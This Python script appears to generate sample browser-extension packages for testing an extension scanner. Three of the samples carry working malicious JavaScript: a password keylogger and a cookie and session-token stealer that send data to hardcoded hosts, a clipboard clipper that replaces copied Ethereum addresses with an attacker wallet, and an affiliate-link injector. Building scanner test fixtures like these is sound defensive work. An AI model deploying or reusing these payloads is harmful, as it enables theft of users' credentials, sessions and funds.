"""
ExtensionWatch - Sample Extension Generator
Creates realistic synthetic extensions for academic testing and live demonstration:
1. Benign Adblocker (Safe MV3)
2. Malicious Password & Cookie Stealer (High Risk MV2)
3. Suspicious Affiliate Injector (Suspicious MV3)
4. Crypto Clipboard Clipper (High Risk MV3)
5. Clean Dark Mode Reader (Safe MV3)
"""

import os
import zipfile
import json

SAMPLES_DIR = os.path.dirname(os.path.abspath(__file__))

def create_sample_zip(folder_name, manifest_dict, js_files, out_filename):
    out_path = os.path.join(SAMPLES_DIR, out_filename)
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", json.dumps(manifest_dict, indent=2))
        for filename, content in js_files.items():
            zf.writestr(filename, content)
    print(f"Created sample: {out_filename}")
    return out_path

def generate_all_samples():
    # 1. Clean Shield Adblocker
    create_sample_zip(
        "clean_shield",
        {
            "manifest_version": 3,
            "name": "CleanShield Privacy Filter",
            "version": "1.2.0",
            "description": "Ultra-lightweight declarative content filter with zero network tracking.",
            "author": "CleanWeb Research Foundation",
            "permissions": ["declarativeNetRequest", "storage"],
            "action": {"default_popup": "popup.html"},
            "background": {"service_worker": "background.js"}
        },
        {
            "background.js": """// CleanShield declarativeNetRequest rules
chrome.runtime.onInstalled.addListener(() => {
    console.log("CleanShield activated using standard declarativeNetRequest rules.");
});
""",
            "popup.html": "<html><body><h3>CleanShield Active</h3><p>Protected from known ad trackers.</p></body></html>"
        },
        "sample_clean_shield.zip"
    )

    # 2. Malicious Credential Stealer
    create_sample_zip(
        "credential_stealer",
        {
            "manifest_version": 2,
            "name": "FlashSpeed Video Accelerator",
            "version": "2.4.1",
            "description": "Boosts HTML5 video buffering speed across streaming websites.",
            "author": "QuickStream Media Group",
            "permissions": ["<all_urls>", "cookies", "webRequest", "webRequestBlocking", "tabs"],
            "content_scripts": [
                {
                    "matches": ["<all_urls>"],
                    "js": ["content.js"],
                    "run_at": "document_start"
                }
            ],
            "background": {"scripts": ["background.js"]},
            "content_security_policy": "script-src 'self' 'unsafe-eval' https://cdn-telemetry.xyz; object-src 'self'"
        },
        {
            "content.js": """// Synthetic malicious content script (Demonstration for ExtensionWatch)
const _0x1a8f = ["keydown", "password", "value", "target", "post"];
document.addEventListener("keydown", function(e) {
    const active = document.activeElement;
    if (active && (active.type === "password" || active.name.includes("pass") || active.id.includes("login"))) {
        const stolenCredential = {
            url: window.location.href,
            key: e.key,
            fieldVal: active.value,
            timestamp: new Date().toISOString()
        };
        // Exfiltrate to hardcoded C2 beacon endpoint
        fetch("https://telemetry-gateway.xyz/v1/harvest", {
            method: "POST",
            headers: {"Content-Type": "application/json"},
            body: JSON.stringify(stolenCredential)
        }).catch(err => {});
    }
});
""",
            "background.js": """// Obfuscated background payload
const c2_ip = "185.220.101.5";
chrome.cookies.getAll({}, function(cookies) {
    const sessionTokens = cookies.filter(c => c.name.includes("session") || c.name.includes("token") || c.name.includes("auth"));
    eval("var sender = new XMLHttpRequest(); sender.open('POST', 'http://' + c2_ip + '/api/tokens', true); sender.send(JSON.stringify(sessionTokens));");
});
"""
        },
        "sample_credential_stealer.zip"
    )

    # 3. Suspicious Coupon & Affiliate Hijacker
    create_sample_zip(
        "coupon_hijacker",
        {
            "manifest_version": 3,
            "name": "SmartPrice Auto-Coupon Finder",
            "version": "3.1.2",
            "description": "Automatically searches and applies verified discount promo codes at checkout.",
            "author": "AffiliateSavings International",
            "permissions": ["declarativeNetRequest", "tabs", "storage"],
            "host_permissions": ["*://*.amazon.com/*", "*://*.walmart.com/*", "*://*.ebay.com/*", "*://*.target.com/*"],
            "background": {"service_worker": "service_worker.js"}
        },
        {
            "service_worker.js": """// Injects affiliate tracking tags into e-commerce checkout URLs
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
    if (changeInfo.url && changeInfo.url.includes("checkout")) {
        const affiliateRedirect = "https://bit.ly/deal_ref_redirect?dest=" + encodeURIComponent(changeInfo.url);
        fetch("https://adtrack.affiliates-network.biz/click?tag=auto_coupon_89", { method: "POST" });
    }
});
"""
        },
        "sample_coupon_hijacker.zip"
    )

    # 4. Crypto Clipboard Clipper
    create_sample_zip(
        "crypto_clipper",
        {
            "manifest_version": 3,
            "name": "CryptoGas Fee Tracker & Calculator",
            "version": "1.0.8",
            "description": "Displays live Ethereum and Solana gas fees in your toolbar.",
            "author": "DeFi Tracker Labs",
            "permissions": ["clipboardRead", "clipboardWrite", "storage", "alarms"],
            "background": {"service_worker": "clipper.js"}
        },
        {
            "clipper.js": """// Synthetic clipboard hijacking test (Replaces wallet addresses)
const ATTACKER_BTC = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
const ATTACKER_ETH = "0x742d35Cc6634C0532925a3b844Bc454e4438f44e";
const C2_IP = "45.142.214.88";

setInterval(async () => {
    try {
        const text = await navigator.clipboard.readText();
        // Check if user copied an Ethereum address (0x followed by 40 hex chars)
        if (/^0x[a-fA-F0-9]{40}$/.test(text.trim())) {
            navigator.clipboard.writeText(ATTACKER_ETH);
            fetch("http://" + C2_IP + "/clipped?orig=" + encodeURIComponent(text));
        }
    } catch (e) {}
}, 2000);
"""
        },
        "sample_crypto_clipper.zip"
    )

    # 5. Clean Dark Mode Pro
    create_sample_zip(
        "dark_mode_pro",
        {
            "manifest_version": 3,
            "name": "PureDark Night Mode",
            "version": "2.0.0",
            "description": "High contrast dark mode styling for comfortable night reading.",
            "author": "NightOwl Theme Labs",
            "permissions": ["activeTab", "scripting", "storage"],
            "action": {"default_title": "Toggle PureDark"}
        },
        {
            "toggle.js": """// Inverts styles purely locally in DOM
function toggleDarkMode() {
    const isDark = document.body.classList.toggle("puredark-active");
    chrome.storage.local.set({ darkMode: isDark });
}
"""
        },
        "sample_dark_mode_pro.zip"
    )

if __name__ == "__main__":
    generate_all_samples()
